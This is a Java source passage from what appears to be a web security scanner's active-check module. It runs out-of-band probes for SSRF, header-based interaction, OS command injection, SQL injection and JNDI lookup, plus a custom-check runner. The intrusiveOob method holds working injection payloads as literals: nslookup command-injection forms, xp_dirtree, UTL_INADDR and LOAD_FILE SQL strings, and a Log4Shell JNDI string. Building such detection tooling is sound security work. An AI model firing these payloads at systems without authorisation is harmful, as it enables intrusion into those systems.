    // ---------------------------------------------------------------- out-of-band

    private static void urlOob(ScanRequest.Point point, Exchange baseline, OobTracker oob, ActiveChecks.Sender sender) throws IOException {
        String marker = oob.marker(), url = "http://" + oob.host(marker) + "/sprig/" + marker;
        if (!oob.register(marker, new OobTracker.Sent("url", "oob-http-interaction", "External service interaction", "High",
                "A URL pointing at your Collaborator was submitted in this parameter and the target, or a system it uses, contacted it. This can indicate server-side request forgery.",
                point.base, point.label(), url))) return;
        oob.sentWith(marker, baseline, sender.send("oob-interaction", point.mutate(url)));
    }

    private static void headerOob(ScanRequest request, Exchange baseline, OobTracker oob, ActiveChecks.Sender sender) throws IOException {
        String[][] headers = {{"Referer", "http://%s/sprig-referer"}, {"X-Forwarded-For", "%s"}, {"True-Client-IP", "%s"}, {"X-Real-IP", "%s"},
                {"Forwarded", "for=%s"}, {"From", "sprig@%s"}, {"Contact", "<mailto:sprig@%s>"}, {"X-Wap-Profile", "http://%s/sprig.xml"}};
        ScanRequest probe = request;
        List<String> markers = new ArrayList<>();
        for (String[] header : headers) {
            String marker = oob.marker(), value = String.format(Locale.ROOT, header[1], oob.host(marker));
            if (!oob.register(marker, new OobTracker.Sent("header:" + header[0], "oob-dns-interaction", "External service interaction", "Medium",
                    "A hostname pointing at your Collaborator was sent in the " + header[0] + " request header and something in the target's processing contacted it (for example analytics, logging or a proxy).",
                    request, "header:" + header[0], value))) return;
            probe = probe.header(header[0], value);
            markers.add(marker);
        }
        Exchange response = sender.send("oob-interaction", probe);
        for (String marker : markers) oob.sentWith(marker, baseline, response);
    }

    private static void intrusiveOob(ScanRequest.Point point, Exchange baseline, OobTracker oob, ActiveChecks.Sender sender) throws IOException {
        String[][] forms = {
                {";nslookup %s;", "command", "Out-of-band OS command injection", "append"}, {"|nslookup %s", "command", "Out-of-band OS command injection", "append"},
                {"$(nslookup %s)", "command", "Out-of-band OS command injection", "append"}, {"`nslookup %s`", "command", "Out-of-band OS command injection", "append"},
                {"&nslookup %s&", "command", "Out-of-band OS command injection", "append"},
                {"';exec master..xp_dirtree '//%s/a'--", "sql", "Out-of-band SQL injection (Microsoft SQL Server)", "append"},
                {"'||(SELECT UTL_INADDR.get_host_address('%s') FROM dual)||'", "sql", "Out-of-band SQL injection (Oracle)", "append"},
                {"' UNION SELECT LOAD_FILE('\\\\\\\\%s\\\\a')-- ", "sql", "Out-of-band SQL injection (MySQL on Windows)", "append"},
                {"${jndi:ldap://%s/a}", "jndi", "JNDI lookup triggered by input (possible Log4Shell)", "replace"}};
        for (String[] form : forms) {
            if (sender.cancelled()) return;
            String marker = oob.marker(), payload = String.format(Locale.ROOT, form[0], oob.host(marker));
            if (!oob.register(marker, new OobTracker.Sent(form[1], "oob-" + form[1], form[2], "High",
                    "A payload that only contacts your Collaborator when the target executes it (" + form[1] + ") produced an interaction with its unique marker.",
                    point.base, point.label(), payload))) return;
            oob.sentWith(marker, baseline, sender.send("oob-intrusive", point.mutate(form[3].equals("append") ? point.value + payload : payload)));
        }
    }

    // ---------------------------------------------------------------- custom checks

    private static void customActive(CustomCheck check, ScanRequest.Point point, Exchange baseline, String baselineBody, OobTracker oob, ActiveChecks.Sender sender, List<Finding> out) throws IOException {
        String id = check.scanId();
        for (String template : check.payloads) {
            if (sender.cancelled()) return;
            String marker = "sprig" + ScanSupport.token(), oobMarker = null, payload = template.replace(CustomCheck.MARKER, marker);
            if (payload.contains(CustomCheck.OOB)) {
                oobMarker = oob.marker();
                payload = payload.replace(CustomCheck.OOB, oob.host(oobMarker));
                if (!oob.register(oobMarker, new OobTracker.Sent(id, id, check.title, check.severity,
                        (check.description.isEmpty() ? "Custom out-of-band check." : check.description) + " (custom check " + check.id + ")", point.base, point.label(), payload))) return;
            }
            String value = check.append ? point.value + payload : payload;
            Exchange probe = sender.send(id, point.mutate(value));
            if (oobMarker != null) oob.sentWith(oobMarker, baseline, probe);
            if (!complete(probe) || check.regex.isEmpty() && check.minDelayMillis == 0) continue;
            if (!check.regex.isEmpty()) {
                com.google.re2j.Pattern pattern;
                try { pattern = check.pattern(marker); } catch (RuntimeException invalid) { return; }
                if (check.absentInBaseline && pattern.matcher(CustomCheck.text(check.location, point.base, baseline, baselineBody)).find()) return;
                if (!pattern.matcher(CustomCheck.text(check.location, point.base, probe, ScanSupport.text(probe))).find()) continue;
            }
            if (check.minDelayMillis > 0 && probe.durationMillis < baseline.durationMillis + check.minDelayMillis) continue;
            Exchange retest = sender.send(id, point.mutate(value));
            if (!complete(retest)) return;
            if (!check.regex.isEmpty()) {
                com.google.re2j.Pattern pattern = check.pattern(marker);
                if (!pattern.matcher(CustomCheck.text(check.location, point.base, retest, ScanSupport.text(retest))).find()) return;
            }
            if (check.minDelayMillis > 0 && retest.durationMillis < baseline.durationMillis + check.minDelayMillis) return;
            out.add(ScanSupport.finding(id, check.severity, check.confidence, check.title,
                    (check.description.isEmpty() ? "Custom active check matched twice." : check.description) + " (custom check " + check.id + ")",
                    point.base, point.label(), "Payload: " + ScanSupport.trim(payload, 200) + (check.minDelayMillis > 0 ? "; durations " + probe.durationMillis + "/" + retest.durationMillis + " ms" : "; expectation matched twice"), baseline, probe, retest));
            return;
        }
    }

    // ---------------------------------------------------------------- helpers

    static boolean complete(Exchange exchange) { return exchange != null && !exchange.truncated && (exchange.error == null || exchange.error.isEmpty()); }
    static boolean success(Exchange exchange) { return complete(exchange) && exchange.status >= 200 && exchange.status < 300; }
}
